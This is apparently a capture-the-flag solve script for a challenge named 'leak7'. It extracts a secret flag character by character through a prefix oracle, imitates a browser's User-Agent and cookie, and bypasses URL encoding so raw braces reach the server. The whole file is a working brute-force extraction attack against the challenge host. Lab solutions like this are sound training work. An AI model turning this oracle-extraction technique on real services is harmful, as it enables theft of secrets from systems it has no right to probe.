#!/usr/bin/env python3
# leak7: prefix oracle. The server says "yes" (200) when the flag starts with our guess.
# Usage: python3 solve.py
# If every guess gives 403 but the browser says "yes": run diagnose.py and copy the way that works.
import string
import requests

URL = "http://leak7.chal.deti:8016/oracle"   # oracle endpoint
PARAM = "prefix"                              # name of the form field (check F12 -> Network)
CHARSET = string.ascii_lowercase + string.digits + "_}"   # add string.ascii_uppercase / "-" if stuck

s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
s.get(URL.rsplit("/", 1)[0] + "/")            # pick up any session cookie, like the browser does

def is_yes(guess):
    # requests ALWAYS turns { into %7B (params= and even a hand-built URL, via requote_uri),
    # which may not match on the server. Prepare the request, then overwrite .url so { goes raw.
    # The charset has no & # ? or space, so it is safe not to encode.
    req = s.prepare_request(requests.Request("GET", URL))   # POST form? -> s.post(URL, data={PARAM: guess})
    req.url = f"{URL}?{PARAM}={guess}"
    r = s.send(req)
    return r.status_code == 200               # or: return "yes" in r.text.lower()

assert is_yes(""), "empty prefix should be 'yes' -> wrong URL/param, run diagnose.py"
assert is_yes("flag{"), "'flag{' gives 403 -> run diagnose.py to see which request works"

flag = "flag{"
while not flag.endswith("}"):
    for c in CHARSET:
        if is_yes(flag + c):
            flag += c
            print(flag)
            break
    else:                                     # no char worked
        print("stuck at:", flag, "-> widen CHARSET or check the oracle")
        break

print("FLAG:", flag)
